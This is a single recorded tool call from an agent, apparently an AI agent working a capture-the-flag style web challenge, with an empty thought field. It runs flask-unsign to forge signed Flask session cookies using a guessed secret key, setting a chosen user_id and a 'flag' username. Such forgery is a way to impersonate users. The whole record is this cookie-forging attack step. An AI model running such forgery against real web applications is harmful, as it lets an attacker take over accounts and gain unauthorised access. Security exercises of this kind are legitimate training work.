# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"flask-unsign --sign --cookie \"{'user_id': 10019}\" --secret 'your_secret_key'; flask-unsign --sign --cookie \"{'user_id': 10019, 'username': 'flag'}\" --secret 'your_secret_key'","timeout":15},"identifier":"flask_unsign_sign"}
```

